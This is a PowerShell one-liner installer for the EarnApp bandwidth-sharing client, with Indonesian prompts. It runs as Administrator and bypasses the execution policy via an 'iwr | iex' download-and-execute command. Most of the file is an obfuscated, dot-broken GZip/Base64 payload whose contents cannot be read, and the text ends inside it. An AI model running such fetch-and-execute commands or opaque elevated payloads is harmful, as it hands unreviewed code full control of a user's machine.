# EarnApp Windows One-Liner Installer — Self-Contained (Zero Python Required)
# Windows equivalent of gf1.txt (Linux)
#
# ONE-LINER (CMD as Administrator):
#   powershell -NoProfile -ExecutionPolicy Bypass -Command "iwr -useb 'https://raw.githubusercontent.com/joykomuslimat-ui/REA-Earnapp/main/gf1-win.ps1' | iex"
#
# Local CMD (as Administrator):
#   powershell -NoProfile -ExecutionPolicy Bypass -File "e:\Project\REA-Earnapp\gf1-win.ps1"

param(
    [string]$ProxyInput = "",
    [string]$EarnAppToken = "",
    [string]$AuthMethod = "",
    [string]$DeviceName = "",
    [switch]$ForceReconfigure,
    [switch]$NewNode,
    [switch]$NoKillSwitch
)

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Write-Host ""
    Write-Host "  [!] Jalankan CMD / PowerShell sebagai Administrator!" -ForegroundColor Red
    Write-Host ""
    Write-Host "  Cara:" -ForegroundColor Yellow
    Write-Host "  1. Klik kanan Start -> Terminal (Admin) / Command Prompt (Admin)"
    Write-Host "  2. Jalankan ulang command one-liner ini"
    Write-Host ""
    if ($Host.Name -eq 'ConsoleHost') { Read-Host "Tekan Enter untuk keluar" }
    exit 1
}

$ErrorActionPreference = "Stop"
Write-Host ""
Write-Host "==============================================================" -ForegroundColor Cyan
Write-Host "  EARNAPP WINDOWS ONE-LINER INSTALLER (ZERO DEPENDENCY)" -ForegroundColor Cyan
Write-Host "==============================================================" -ForegroundColor Cyan
Write-Host "[*] Mendekode payload (native .NET GZip + Base64)..." -ForegroundColor Yellow

$PAYLOAD = @'
H4sIAAAAAAACCu29.+3raSLY4+r+foppm.2tAx2NhJOk22p0Ns.kjDxhc/gzvSOvd0y.yKCAJUYScTyJv+/3.EOdtz
h/nXc4LnFc4.a626qEoqgXCc6dl7.Nz0Tg1T3WrVq3df3.J+4/5l7oRqx2Mvdb.UWt47fleFIdOHIRr.37PdB/1Ag6
zthH5r.NmPvPH8Y3ETs1Xw6.Zb3jvbe9J6w/9313.yh6x46srb+A5U1Xq.peMPb7xhPGZtf+T5.Lqt83K5iczWzgdM
j.FvNGKvB3OwoGkwja.g2agbVnB8aa1wTSI.3GEyCliDGwcaeutN.p7XejRcPxqzS6X58.DLXhz9MNdrLf3Txo.HbH
IuXJFS5lhyslV.XPjizGZ195MLDUzn.sKpO7F34bnwxnw2d.2A0vbjz/QhS7GATX.1CQ0+lf22vXnOMVo.OKlBoVq9
Xmenp539.DXbsT/HFD9SP54+Y.E8muvxMjmsVe4MOI.WvM4qB14/oQNYWqD.eHrL4kCNzxkMgrkf.s4+ewwJnHo9ro
XsF.UDCuxcHE9dkm2wuC.iefyMVUaW1t/obLO.IPY+unK1Z2Hw6XaD.8Sq++9ENYXE+wqpC.T0MvmohVOsAqVJZF.t
LA0cv829q5dbLXJ.X9YGY8cfuQ8PdDMn.dK4raziT9wDZ0Pt5.uYs9dvzZPGa7rFTa.MN+KZerTxCzvYXHH.h248Do
a2t/vuR2/g.HjkwO/0tTf28/CoI.B+6JOwj8K280D93U.6yP35igYZp4GCJcc.LNeqa2vldhgGYWuA.m92FrXND1x9
Qd3uB.H3v+3C2t4RxHsKeR.VgA+UKbnTV0fICIp.+/7Ijes9N8SBdwPP.jw8d3xm54Xmz2XMH.89CLb6G1OBgEU2hA
.lDaf929nLhTvT6PG.9tra1dynwbGD49eV.8nWVsc/sHRR3a2+C.KGal9z+es/J1idVg.OdxRCMA43AumQch+.c6fT
4IbdJS0cv+UN.pFt4lNPC69CFXdMa.eNc6OaImUg18V3gI.7ZMT6yT+ntPCiTt8.zuJxCK2Ur/WG3pww./jEaqpR2S
+xH9nS7.mm1q79bByazF4S1U.8q5YpYx16qcdVgOc.yOSv+olzc9rBOe5N.Aavwhu/gv4GDqOzz.3dqbkzV98ICJYV
1a.3S571znaP37XAzz1.6vTgQB7u7snx339j.naNev3Vw0D4hhFuy.jy/VrsKKAoGxLxzl.7nGUq2PYLxqeanU7.lv
b3nXDyOnRu08Mv.wSF42eq1+XIi4DfP.COCd630nds7kEabL.AA7Dy84RU2Wp5tml.58MLANBe6sU0GEXw.Zu/V64t
XnYO29oYQ.VR3PLrxHnHzxyqg5.n3vDevwphrdHvd6h.1m7n6MyPomu8EOBl.f7vHzJfqthIlYFPw.MtNKwEpCofpw
itPp.tfun3Yv239vqtbhK.apEbz2eikW6PiohG.XP9js3cbxe71SRDE.Z/zrzvaZuEG6wY0b.9sYA/GcfG/Wtsxn+.
jvC3HPTp0cVR65Cv.R7K+W/Dq1buL1yfH.p139VYKxcK/m8dWz.o+BlcA0lAMfVji8/.wK3E+CDqffcTAHH/.1bO2P
wiGgEUr5Stn.GsE9u3YFAOHgZVwe.MoClFxVa6Q2Gk4Z/.cfuqAPaEL7HhDrTH.6F/ESGyfbr8ATk+N.MC+rdR2gIq
CxL+x4.HteOgHpYg/P1Pas9.6Aca7PXbXdaAC5Au.Gxg83jY/sEBe0eoy.xiMwxSPAb9LKtXsN.A64F/vS2+vADgxV
j.pUP3eu7EbCJuISfy.xA3NTz+QHAg+b+gC.e87KgCXkt1P17R19.g7voqPXyoH3xtge/.CUHptxVipNJWCRCR.C/u
JPxrwY608uBod.BM7QxRuU7/XaGlau.9N0oFnskD2CVo7qa.H8Qsc3/q75JbXUJE.OXRuoIcXgP/w52s3.ruGtB9cf
S3XCahL2.GAIi/Gyx9EWJmCwI.2wCOEn55L9QTkWYw.mYt6P/Sue7ETxpX3.QNOE51ufXrVfvarS.87Y/rJR+D0tVV
ZGW.jCrXrglXr/9X5ezm.UXW3Uv+xWl7HBcRZ.vC8f4ls3et84P8d+.5M/tc8Ynx/+l5rD8.OmHwizfHvf76ubgs.t
Ofd4xN4XtVmYKJX.21PG3mYABkjZyLue.wS01hILX84njN/Pu.CXubsHaWEVeb5lMx.3nIlPcHTXvuEJgJt.VeaRGz
ZT7YkCcHvd.2W6wd2MYTLKN0MLx.FKHyxHWGaoyv574D.MxNzBhbpF1b5DQrN.4KkH5DKSiddONJ8k.hS6dcF5l73/
b9M9L.5maLLhBm5Y6/P/LP.1/XNoLHQAcwuDQFS.pZoq202V5QtmL3sq.j6p1HbNPteNbEnCW.NPbO0li31etlG+NP
.FzVmoIU4nLvG6+O3.hLlozSf5kFhP1lue.jDuOXTiaUJ3IBU9e.ZTFIsZMBQAVbaeBQ.BhA/gkMxnE/m/qiZ.S2jm
nIox/G3OgjAu.LSvQRKD3gd1ozpwo.ugnCYV4VIjCeNDc3.MzVeLOkOMWAwbrLR.NLh0pvVw5s3qU+AQ.JUF03dx5s
rXVaCK4.NLZ3qN3HT54uIugW.L67JoWln8dA8ZXyt.SxoCNGtqv/SjQPCq.FVSoly/R+BdYJOM8.loHZQdZHECynoa
cz.kWupIwuF6zjcNfN4.KhYR33dhsVN4AZ6e.ws50/KsggwvmnmxY.FmG1aDb1YrbeXN9g.25YT/h5KA0t26rvR.wJ
m5SBf3aADQlfd+.67yad5DnXn2P5AO1.kcu28RQvbqoBJ91+.qMX5E++S5QCePI7M.7TGm8zi9olQBxpxa.URouvUu
PWNRo5KEb.DQmm6+9o9bfz67/L.q/9Yq79jq5/CRzDD.GpwM+qvfCa3afzq1.f27Vfq6f1c4flddl.qToRF9E7Lx5X
1usA.pvI5EBfJUwlBwLyy.Ep0dgSa9oTNhH50p.sCrqXiNJF2zqnAFa.cNgwuHY8xKN3a/yk.dI2RnQ3laN4DU3JO.
r6cx0rrGo1HMnj55.svPEGAmCvRgJ0Ebz.iAGWnDisUaOiqssK.7o9O2r3j05RLJl7i.c6P5U4HZ2BBRhMBu.oqeh5
8FlcemG8Bx6.dfgEgcJWUjMYuhsK.IVeaLIcxX8+AWUey.HPcdx4EdwF2ForG9.gw4Q9yHwm0hCag0h.EZ/stSFaWk
i6ZvGi./qR12j+uHXSO3rLW.W+ATJS9fOe72OsdH.rQNgO/hGDz1Bnk1c.LpRbSJ2Z90XXAWTH.1i0SwnUOLFcoe+W
i.QlhwwJBS7gk3wubQ.icaXgRMON5ZdA2av.1PIUNiiCexNudYTP.Nq4ngwM2n7AIrh1W.ufQih9H2+A5Q57QH.65I
Jxufr1fqyfssw.l45v3i+SK+sbglD2.no9gl3oXBB0dDd4E.B0b6Lq4Z4/JICRSN.gsYdwIEhkSBmroGh.nx7wER1Y
qgEbzNSq.A6TOIgLrDSYHP3Sv.nPk0rpaMRmke1DCf.Bn5NZsFMgab+Novo.8TyZgKv/0riHZjFZ.Emed+Qfo+s/dN
3dN.+Ld7J/iA7qkg/OHh.6V3zR/HhtH6qLV3w.hDwCNZAwrzX3H2y9.QfzWOn+6zyq64IoU.DYgoH6FCoLqeIPb1./
U6PKqxbuj0Mhi5D.iKIp5KsMpLSsoLog.3U0iSGPa7DS4MyeW.K83XhQ/6FA8dfw7D.3mTGGaP5vjn5dvKT.bUBkvT
iYCbXOZsSF.1BEgCAD7H5hzfenh.rjAnmnqAFZzIRV66.Cst4sg9PUZ8Fr7+Z.GMUfjV1AP4ijhOLp.BybGyIcYudd
QwAlh.uUdOyOQAccg/wD17.40+BFUF0N3BCErsk.Aq+IC7xKpixzQxe+.bfeQXtWe9fbf6r/m.MxxLFIT4sAhclRTi
.wlWvCZ0Ag7FI+ZlF.LgKnHiUrcFhhZ6Ak.oYqSEmli30NUKnqX.89gdYjdwz7kXAPH4.SvSOX7WB7WyX8mQw.NDLV
2YJhnQAsf3Rr.R24s9Xsn8ymUfQ1I.Z8YSqWVOP0o+iJPL.NGKv827shq6SDqE0.aN8Duta5pTWRbIbY.HjxfX1jeK
JcMCuYA.l/PQnbrwZ6tO/8G2.XTvRhDW2n4kH238t.+4i38iomJZdXJLKz.1pu67owBZAwCIDeB.8YCz9caZAX0lpd
8c.8D/AocBGvTG74twx.YKf5J47ofECKqNjk.pJEm8+NCdSW+C6ZD.JNMruuBOCt4XLBDn.TaoZjo+aS3g9ORCD.0x
PbQXJk1dUCIFN8.LJBgQH9CBT5/c9LU.dRUu6EuUUowRX9T+.yoj2HnojomB0fS9h.M3FF1EvJ3fo924dd.A9ASuBt
x3GDq4bIA.QkGkLylQVHyJK+bX.bo8FqJ2F0tW1Mvx7.0do/7BxddLhYlyuX.hLx0OIOZIYkhgL6/.18UHLldg1Q6C
gTMl.Gn5n59nPAAYxHFbW.jmLncupFY7gm7duS.LFPmgOCCx25rOAzp.PCdMxufGxs5d5awu.vlU/79wh20E0Sqaa.
xp40tn86q9PZUr32.ANoHsey2BgcNbs2G.JjDl0zaIttQ6yTJm.x2u6bKrnAn+BWwL4.awj7NIGflY64hZpm.i8DO1
FgQA6MVe8ia.1G5QDglriFzF0GET.pFa4/jcBgESbl9w/.OTfgBhKD0zlcOfxe.qnKZ/vFJ53UH+AO1.9+XBPJy2P7
kLVURY.hmuBktsJkAC/nsZx.PIuam5vOzKt7M+/q.th6EI8Tm8oU3cPyx.80+P2AL9xWDsDoCc.rsNx+ScQqgDqxg2
U.gKXcJw1RiGFnCGQu.8C/5Aecxd9nvpR9/.B877C1y3aq61x6x2.FQHNVxtw2K6hMQLg.RfYEnl07n+g3e8Zq.b4H
+wKkKdJilmw9a.QKf8vdPfO95vEw25.lR4SF2wi1O5yIWk+.ksq0TtWWHQki0s2N.pYrP2SVs1iQlY9Vo.9rRYhkZ6
M7Cq6FDn./8693CNkk65R74rF.fq+Vfk2yQnrDjx8g.kPNmE/BKGxjpW2iM.3qWF02KlsNV9QR5J.UZM7s67Wt1gpK
bhS.B05IQvTKpkgkr8NE.NtEnhpwY1+v0wa2z.rht6E3g1CXxCHCRC.AIIISO79ox6JKhDH.qIPO7XqqTWNCpW9H.i
e8gJe45M7yyLoGO.DD2gwiuo5t5gitTb.YFxNvcECyehkFNPf.UKcplvAHXN/bzFj5.igFFfukCKaxjWI4c.EzsNCX
hwUUzdnnPl.VjTRLfDT6tcQEJL2.09dY9rQ2E4sKTSaR.M5zAoKf1AwAHKIMS.s8bWNskPca+pPRbN.h86Y4Z0AGH0
AyNet.l56zEJYz9AWc0vzl.oPH25zVpVvfFpDq6.vDqAHYMeoZkdC9Js.GFhz+/EWqwFyxaVi.tYDPcRniBI4IEaew
.milhz8z95AG1p5cr.LcNeHf8j8Lo1wC1o.2Aj9stpp6ImhANLF./eQDgheR+xLI00HX.AYoM1qzW59MBypbP.QTOy
Ip5jLYtCk12S.rJw7lNe1xB12ypKP.oQBdSajjNTCP04Rd.LH/GPu/g7F9oxGE5.GoTeLN73QimZ7vZ6.9Ahvc8J9+
oOEuSd4.RMoOp1qtE1gQsblT.bzBptpIIMXXgwfOv.LuzyFKnDI6iAOveK.mkIpGZk0zKlxbhaN.cBLDmA2tBpIiB8
d7.rYNWt7vf6rdkRc2M.BgtWszyXNroLYrCW.EX9q1PoR2Atmt2Kr.kllxqx6+awYM4KBQ.vOoA6cUlodNg4kwV.KK
RANYNfEpqIpjcY.bA48+lrbrm8/rjW2.GrXRs59/GvzkDOtA.SJXEAvXbh12+IPwh.fk1ke+1PM8A2tVY4.GCOvYK9
iPrxwP5US.qMyD/7J/KRiEvbE3.HdIqWRs6QSNBmDnO.EyWQJbV5Gm2exxeg.vM3gmuFqefp4fdmW.mqJU/5Lg/iEG
nNOp.hg3S3dLRlS0oebyw.kgAwAT6RIVmsozUN.7vzLZA2skKcjFMt0.Nuxbrk1yOfZRwB3B.daoxIhpAJ0XkRSX1.
Kjv1bWYYttlxSH+7.l0Ih/e1oJQxiWs9t.rFwN+W5klWvO9fDp.42+AXWBCi5ALzpeM.Ai2oJbFjfxD8MvLi.8fySF
DSfPjgRynnn.m6qPzRBmAxxktDkF.vj6KN+WVs5m3Vmks.kmwFf5NIAQvgpXRl.7c12VBA3xQuPumon.c9JV3z8uPu
+W0x4n.p/0lUpu3CdSvfupj./dRbYCLn0IuJbSxY.zpUPfjKLxadfK5dF.ATsssVy1n39u65pC.Ae/IMn/x+dVNYi2
E.rWhn0cGDXqSpbWqZ.LSXz5SPaQAovLq/z.MIf65uamLsYAHOPm.5RwgP9rkT2pb9cbj.eiNzokR5/pj/KHJE.jWr
a47jg8bxZeDxl.M5nTqa/wPUgHwlUr.kg43nHR4iAGvQjrc.JMgkaWN1NHKjo5Gl.IK6Xfjgwz0FVfM02.8qBqZTQl
TlI+jtIm.KlbiYeaod55FfI8T.ZW/a6c3zo9iZTgFO.KoZ4pPYfv7ZP/sqF.JDjUC/iJaLBR/wmu.2ic/GaL64fRvc
H3D.a8H0ngDmE15JxPQq.7GA1ykBxrbrdo5LB./Ta28ufMjQV418Jc.gH4g/sk8qH9EbUdg.ytWTeSVilEyNrMQb.F
/tXfMlCN7r20mva.VA2XNNsqQwKjnCay.YpjklS6LebJFn+Rm.Spj8Hm5XYruObxPR.OMyhH94KdwUxqg1t.F8X3Rv
3pz9slw1LE.FNQIw8MpNrab7Odl.6I3G8dCJHdpSAKXY.G2yagCTGkJCy+beI.7EFzKikVbCwt47r3.CttE5gmciP6
zRSz7.kTEaxg9Jd3Ok4BnJ.TLIMRRCQBqGmET7H.5qkRKtTOBTooBp77.w/l4AYbg0E7kwUva.eDS+ZHv7R4T5M7RY
.RtxqkR8CiFbeH8KO.nTebJ2h/U1m4UZus.cfhygzUAUg9fViWC.+zZS5sckZSaDNa7A.4Y4erAKXKhnYM2mx.0zk4
uOi96/T33rAf.mKFZe/jBpQjLxDEl.c78od5KS+lq/dCal.JeYTZJPu+a7G9pYS.k//dcveN4GpLiXE/.PO2aT9H6G
p6epsq2.ej14+k4+bf+9297r.t/cv9jsn8AVWbNdQ.IchimXXeTaylSmtc.c59SaX5myUQeAcbS.3+4aZRF2pbKoc1
xH.ZATASCZNremUWqio.FdxImoWvypWsumYS.GOSCFzvhyI0vgDBC.P7wNw3PvAk8jPV+4.HXiM9jjYKZ+CZrK1.31
DH8gSgvz+feshI.ScsdMii6njsMHgCt.AUcZTU25If63M2ui.QXC/7GQo9VnUgOHo.A+GKk3JShsuXEYzX.YXQSrXH
9YGKOhJel.xHVY7B9z76OD29Bk.EVmZcMeCCG5TbkAx.umpcDN1BgPL1aIxH.PMfv/xG7WuTfryl9.oCjZ+Iau0GfU
izlW.c8dTPD2MFXU/3Ts+.etV5DUex/8bwNcVW.TK/Sk/bBcWv/4tVB.63W2ZD108TLhHqTS.tzNbLCsSWyv39t/m.
V8ixzhJVASb02ZpV.hbNs77TbPvm10zs+.uUAQojKi3pkGQFBa.DL7X3z8+7WcLJ+M2.ysKluaDshRvKtveP.ehcvW
3tv4Q6j1Tbn.6UcXl85gAjfjByA4.sfnWyes24sCUqy9v.38Al0PbxuyPaGVvh.FIZZ0x1m1bqZbrNY.oNNl+sI2fn
5Wb6AN.VkO8P2z13mrvt588.qW8/eYwmWobfbboH.3fsWYKp/8tvFfvug.9Zso9gRA8k177+0F.sEOwb60DfNjYWis
f.tv5+8arVOUha3OZr.ClcLEGM98fBFpfSs.Tv9xYpb+K1Vlq+1u.4t8sr7McMxHzZcpU.xHxpNxdJt3DFKYb6.tVu
iUAlcgtREOIL7.cC+ZGDfokO9hGfFO.7HR7ycCr6u1bWIDO.a2OnSupl96T96wW/.a2k3jZdH7fY+HNWW.1i9nGWSB
dveis/93.vekt9U7d0Bd7LVhZ.s2VUjF702/APUpSp.bmHAwtb3Asspytgu.gRMH6j6O1BI5mO7U.SfCFg0R1fh2NE
hkf.95YtvS8T6bmPVmQ1.4UW3fguf2uFhbThk.b940r6+bUbRexVgL.0SjjCUEtJUpu1hoO.0y6+KdxU+9WZzl0x.h
CJev4YVSDI1tESp.HQQjpF2SSc6gyw1y.gnn6GKbsfHp5GxNZ.92T78fazZ1uFjJuw.kYxl05UnBFGc0sQy.i1kTxa
5DTc6ZX3k6.86VGZ2W/YrhGpeRL.Wl7yPvv4Bji35b0n.DaEILON7LaawdAfy.7JeyNjpa4BHkcQUV.l/LyNEj55GI
mZwdh.VsFtX4VDIXBg82ms.uZET6ESpxck2WHhq.ieQgdG6QzEXRAe+k.mgISPjC0M5NlcdQD.BapZf3RR7B5e6ZyD
.ncrKFeFoNjVbq+ru.aKXvSZ5hG9ByP/eU.IR+t+gK394zvCf4r.94/XNiCi5wCr0P40.AzTmDjk663STg+vN.dMsd
+FnQvsu0xMnH.3NBizsEvCpSpzeW8.4teDYFVzciXb+6Ep.1+KG2ORN+0KzvCsI.tA8AiznQY+Fj162Y.DMeO3KiN8
fVmpWwF.bRky4iSr2ZHeTXIh.5WEs83yJzoh5XjJS.HQLuG1BFNrCc+U6g.aINGZrLeC1Av9emi.DLpLWyxPWKQfMP
m0.2exESDUch2QVWoFS.Gsgrl1nxW/ghtzNe.yFHVGMKhM3FrxHSe.htNkBGPNVm+mfZ/r.z2+0HxHgGh7HizuG.lw
wcMdfBTY64/JlX.ugNitFwx1wJWEONa.pB/Obqovyp/H6No2.uytlsZnZZlJQnzE5.4IxvI6Cgp68BoG6c.WyulUeb
uH8q+/4R+.1vYB+5BzEOd7vU+s.JHxKNrdKrCas3V85.1970lnsLL7Hzzyrm.sifmot5BI9crZwBw.5zkRmQEmbBPS
LLZK.RwDcb4LZ8vfQmpxF.KXWIzYH2glAp5158.Ru0nztYj7Qr3UcBV.OnQBKgbskTFw8fAu.22ZRPSNtSA7toQHB.
C3MB5SQTtoLakZNP.WUUaq6zKms/NKlcd.f+h+Sprnbt28nsdf.5hFi6ZEnlvN3GZA9.Gc4o5iQwTlZoHXxT.Z5Q/z
iGlIITQ/HXY.GGQ8ULJksI45TCRx.4kbB9KPAjDrxg+E/.0sbL6mEhs3o5QFXp.zradDow55Saw70fc.KwDZOTEnvH
+SIS3b.LxM5kR8vQTa0fhOE.k/stPI5Unxf+rne6.oq9+wC+ehYvP4V5f.f2ROX95i1ABCKDrx.qV06o5sNcdzEQcv
G.qUHqFGhx/mN0kyES.DR8/LE3efVx4pP5v.8/FL6F+BAJBRNPRz.vGlYjvx2YUTsmuPF.Buu8YqqxnA4zNNWq.feS
1mwJ+UhYgmGVW.P0X6Z+d7z6U0R4As.cH/uU+9RhW9xPPc7.5i7f27EzU3kV505O.GwwaKAeUP7bVDx7q.QA11EVTk
jliKO8Wu.PSHI0NrMGZQ2MMMX.wNJ17ny/rutta9cL.gLb4Evwr53yvSer4.rEJDIh83GU8OqnGf.NwPOeQhSBel/K
Fxn.JABw37wkFYB25DXe.O6U/yGDW1IWGBllR.ijMWxEpr6MzQFKyw.pziSL/OIX2Cns4Sw.4JZsBml8tygUIQ1s.N
PeGPByhovJew6O0.jGVEswb+5s3bg8Pm.We83AIDDs715GMJ4.cbRhMAW0dSYCAURn./cHMm511Maayi9rR.M9V8dE
admpR2mVun.HEVcPJ1m6bWFF2Ox.cvBaI8pSAWiYmRvG.t8ysL6MP4L84aDe0.xxGo1pMSCyxD0AcK.IIZ2mEuq/Yj
7QPKq.itxTy8AxCqy7ukEL.Mk/VutGkG6UcIzmo.PdpNcwI6uS7p9IsM.ja74BlwdzjBwyMq2.Fe2PBzOm2WclPDoF
.S+zNYJoVtSlZ11U+.D2I0+PItFYd8tTij./IHbwsFiQtdxP6hx.CzUKqSQ5uwpfwyqy.uzMAlccFpCHYdSWN.FTZ4
f4UlIsCoTGrQ.hgytYeChtX8HnNG7.H2inIJYZqsJceXea.LoviAKaVrI9VKJpG.zMswc+jcCPtIi4g0.rSWunTg3K
2kiZMBL.7CIj7pSXghrDFwmX.r8LgmiDTqJCIUrGm.sBvkoGpDhxobAGVy.xO3JYIYJWvAIxnMw.A6d9qQRhAFvXq4
IK.do6GqW6chpRCuiNO.YyUDk4iFQ7n+SIXf.i+0O+PcaeHrML8xh.VAtOYin2M8wPM6BZ.wAjRmwkzuc2r6Twa.D+
HCymW1rAhKgGet.0+0HHVRd2pij8mWK.dVfsMOBL9KJ1iXeq.v3YlH0/aRUEZvW+F.oXOLFoeYKQLLXlYN.0S5Xmb5
/6cViNJR/.oB+cwoB2tqH4RobO.lKPGmjDwbkXqXT86.U3PUqVZhiHxs7+ce.ts5rFBpnJW8FfPcG.y1brUjhQqWbE
Xe1P.g+l86A6RCDjBdBeR.XOj35+dll7/d84ah.kpV/L2fJxNshUBDR.5l5n/wStROOARUGI.ygq025lSsClOYoTU.
PHMGYQAALuntWppz.5WtEwQZgCXRSVgv1.4cfcnNk6QhMlUdk8.naQK+8lblBE/N9c1.gnpGMnFbyE/BnNP7.gro56
yC4fHtR8FCO.LbMRRHe29Ya82dH8.miVER3J65DSSssSo.MNUpH4IMFyJhf0tz.yZaPPr0SH1it8ZRV.djAimmgAbo
faJaJC.rZQ2PrKkY1z1iCPl.ZWkoSSEXHnFykBd/.xCqV2iVtJRbM9qDR.XAnUAFX6vtvbm8NN.fs1pi/MXnxmp+FT
T.z1mbR/bALnWdbVlA.8C4hWNXmF0MsT21h.JMMhH0D52g1HolIa.Xr2PBKy82YwGnVeU.W865WdRrex+5Jpsu.EVn
sfa1xjnFVYV0a.mctYjmHJ7GXDagHg.QVutQfqe4++4fYYx.hJze1QhVw1bFeFng.g2S9JK5EZ5sgJLsj.6zLybjLL
aCyXaMQS.jYc6RZ1muZJB16pa.zfZS7wIXv5SjRk2W.zNXGwZJ5yQKPlMeV.FipflKpNXfZ4++fH.Pz/9afvnJ1WTk
Cw2.hxRiLdmsEqgpUyQ8.m01va4m5nmZJxIX0.umoSn6C+A55dBsEU.bgzfuZy6byOtUCg1.Ksm9nW8TJuuvpZE4.f
5zZdNMcjhRs6MAI.hYel9OY/VPQ9UxJg.DGBX695UEhyw0ns0.XeeW6+fsKPCdSYxz.sNi1b1XrNuDiuya2.Uawk0F
gIB5/F5pAm.Vu7K3RdY+11tA7Qw.sViRrHaMCRg8zNpD.LpqgHTCCLwWnlIbQ.++4VoF/gMJVF9CVs.dlijf1nrbb/
zCt1E.hMV5GFx5U/K9mMcU.ZtZjvx5uHvR7e1Ub.y3V10/s4EAyXjBxZ.OpxF8LRUgJ3i1YWl.Gn5X3C3C2QkPbIdg
.xkQkwiJdaPvZM8M4.dml2aMgovuxT1OuN.7vxy6g02uqH3kawS.23QYhqwfzheQ4Xps.Nr72R8f9dpN1/IwR.+gZ7
OQ0GExbCzkas.dfCu9RsP0Bd6GCqW.sk/Ru7po6Z3L5kAV.uJ8cuAgNOm8TQ/Zz.ypDU1QJXRUFTVK3B.sB10Q2RB6
I1Iww/8.7RWwoUyzRWaVxO64.ynADpkEwQ0tpeLP9.kzAEeFZlXsSO2uiU.dYkzcIeZXoAeJXdp.hqnyKiev9ho/N5
5t.YqzYGj2vbrD9N3uA.3J/+VHv6DH8B118R.tsSbwpC4+WSnuiGa.ZhRQr8IbnSld76YR.3hXawUFLG9xm4iST.P+
LWwQEL4jEcBREX.isdAh2bwDfevoNR/.LJjHl+glBeDOJwlt.vjw43nvb3tedDb7j.KMIPMNcgqaapRTKW.FuR3rbH
91Lgj0Hha.Sq9rtAc/Ge/krmxn.bhdBBfFx0jAT0+xm.c7t25f501byCz+J/.sJcrd7DVbNaWF+Y1.qmqewExzVTTv
2c7g.GDIhYT7p+C1/2PGv.QicZdEPam3CT8gTq.6OfTn6XZ+2bjKT35.abveeMofbPO1wgfP.tCLb249FG4/pp7mC.
mzvbpaoRAVJg7WJR.5PQ5EGmQNIAtM4UG.GnWG7CCSsPtvgcz4.6E4ZHf8KfPUxTicc.lU2EZoRuuMmhGKMg.83OUO
einFOOXw3GB.06GstDMXhR5uVjoD.1N72ath5f69byl4l.vysEWeNWkZR1T8J8.TXjxc5RVE04uTPmT.1FRiQGhdb4
tOgJSv.ZE5Foftr5Qme7n/L.CULrelsc9Mn8BMG3.9oTA8MljnskA7qk/.fjGe7Pwhy1Gifk0r.FRNf/MFLg/jywVc
m.sxZyUhIjF8WvRYm7.7Tp3gotIHlW7QepB.d37Tfd30XLYCgUO1./mCGCJtz3gZGM7C2.hiYF3VsMR2o9EIoU.lU3
8yJcTKVHY+xp6.8qn7FjEK0DbuLEYc.yWmFThdQJHcnRN6I.0ypIGyAGjRSBcA+4.+K33QAjyPugwMWUj.XAJToHtv
Z+fnLRs+.MQGsknfzJhtQGKhQ.G0O3lVhsvKBwKkDY.0eI+2aHL6X7rCwgA.xoPTjP6Ydc5dQlNx.tRS1r7qYEmC11
dRo.VLWgKx0xwSkp9lOv.8Mh0qCjPlApIFdde.Blwq+yKVjARqUUTS.qkhZKwriUW7UyvQa.XpbS4pgZJQOSmX/0.W
lQHBWliHTM1A10W.a9HkrAxwXTnbxfD2.9XC3MvzlwaHafQ0G.xRIWFZTc6SILiWAz.yBWv74qDzGYkqEqE.yhQnJr
g1YtY4sgVE.XL3f4X8Y4sxKeyxB.rvnHmfiEpz9/BYrV.bs2CaKE89COocuD4.xe7d+yz0gxB+X7nU.RAWuvqBqdQp
jWRPA.O3uHOBK8r0iQowJp.328xsbkHW0sxtq+/.rh4QHHUKjEsTNtHY.DmVeKfFH5Z9uGPBn.U9eZ3BM6H4D2zr/F
.NXFIsbOYliejoHbN.KkF+pVHWXE5auTIz.QtXZG8e/dSgaxSMR.viZHUgzv4ZxvopBM.pAn1/un5E5mSLm2z.nKgH
xIX4kLL1rEzd.HAPZ4AiyzfQYOA47.M2mqPuNqCW7TzEOJ.HSJR8VgL75QSF8eD.WW6qAcxr5AIxAP2m.Ug6UnZDUl
VC7/tId.eb7wCKloQxKjIQsI.8UdTWwYTasAJ663o.1h+8c7wYNm44dev4.9dh3K8kMNlja0own.kplQsHLyOKeRtD
GJ.mRiHE1YTcTB1J/0p.0U3ImH+dcotpdJfU.FAWTJT41iX/mXXa3.eGIFu3eB2Ci761vV.boEldp/M3yvJflf5.7h
qUpjU4AcAUkktz.n1SLhFoq5c/ejA4F.ngdNuWdxGlqTlpgr.JCrJtSOT4e6ljlC2.qaqqDum47l2NTkPk.kA2XQlo
JWgNWnqMD.n3QQHJfSthPfPE2K.Spxsxo9SMZC92cfH.WkxkehYRTsg8HQc3.NRcj4KTfoFgh/Syd.BWCXPU0XUTkB
MLhI.+mWSoEVf6d9L6XJz.Wn4o5c5+10yIq4uC.5vEsMJVkWWofAtiG.0u9+qZpKBYMZXrb/.+kMj1cAg1/Y+ccA+.
Fk7RIqnLQoNshTou.WM2LlBnVoeM7I9Lm.1DGD3zV5YNYpChEm.uQ+HPIn2Rb1NchB8.eQg3HdTR8sqWL9KJ.tO+qN
mtRZR2aSd+o.+XhXkrmJRWOl/LQr.sE66Q0Cg51KuWBlX.i6//QsSR9c+WGCKJ.DLDIgDuvXQQAHD9m.UIFhl7IR/Y
q148qN.SbIx5AUlyPiD7eHJ.rrVHRLx8/oPQnEtx.E1XgnvdmYJpzg0YQ.wWp2E1MA8QS5evYX.rRnOxq+lsCEc1bZ
A.iNBvEeRnostlwTK/.RfYnPuavTQDlze6R./smbreR7CcXzcz1Z.wlTmwiVlWFTpJXXf.uHQ0JS2FcepV/Y0T.tT9
5KQssQTKlyyKB.W6k+z75AigzxKjRU.eUKkZEK92ie1MBPl.V6eU1A+DWoRdyxIS.gyaycMqcpeKEo1cr.v6iLpeQ0
s3tWZQia.KLYav/lktEV9mIRZ.yjADCi43yYi4rhP7.wtAWkRWt4ess+CRD.FqPQEpt+RK5cMLHm.GlWzJkcpOxBsf
GYx.N0rlK4Va3AeigPm0.4vdEGu1zVq6oFjBp.o8rxWhFRBnkGKbIo.ytoOpaNhRHO4hjPL.gR3IPUktwpo++Ui3.V
MzGm4GrA41h3GHL.v82LRyzWm1rLM+mS.ccrSy5rZAxiGbouT.QVwnfEBfsRW5IVZ6.eQ0XjxllXbNMkJeF.wFAT1S
nlOIcHHQQS.U84o34Jp7UGmtXCY.H5ypIyQKNpqEU2/a.QlQ1vKyC1iWMa8bB.01celDSMvYN26+gU.hnHoXic5TsX
